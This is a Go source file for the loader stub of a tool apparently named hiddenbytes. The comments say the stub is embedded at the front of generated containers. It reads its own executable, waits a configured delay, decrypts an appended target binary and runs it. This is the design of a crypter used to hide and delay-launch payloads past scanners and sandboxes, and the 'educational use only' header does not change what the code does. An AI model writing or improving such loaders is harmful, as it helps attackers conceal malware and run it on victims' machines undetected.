// Command stub is the loader that is embedded at the front of every generated
// container. When the container runs, this program waits, decrypts the
// appended target and executes it. It has no command line interface.
//
// Educational use only. Test inside an isolated virtual machine.
package main

import (
	"fmt"
	"os"
	"time"

	"hiddenbytes/internal/hb"
)

func main() {
	self, err := os.Executable()
	if err != nil {
		fail(err)
	}
	meta, err := hb.ReadMeta(self)
	if err != nil {
		fail(err)
	}

	fmt.Printf("[INFO] Execution delayed by %d seconds...\n", meta.Delay)
	time.Sleep(time.Duration(meta.Delay) * time.Second)

	plain, err := hb.Decrypt(self, meta)
	if err != nil {
		fail(err)
	}
	fmt.Println("[INFO] Binary decrypted successfully.")

	cmd, cleanup, err := hb.PrepareExec(plain)
	if err != nil {
		fail(err)
	}
	defer cleanup()

	if err := cmd.Start(); err != nil {
		fail(err)
	}
	fmt.Println("[INFO] Target program executed.")
	if err := cmd.Wait(); err != nil {
		fail(err)
	}
}

func fail(err error) {
	fmt.Fprintf(os.Stderr, "[ERROR] %v\n", err)
	os.Exit(1)
}
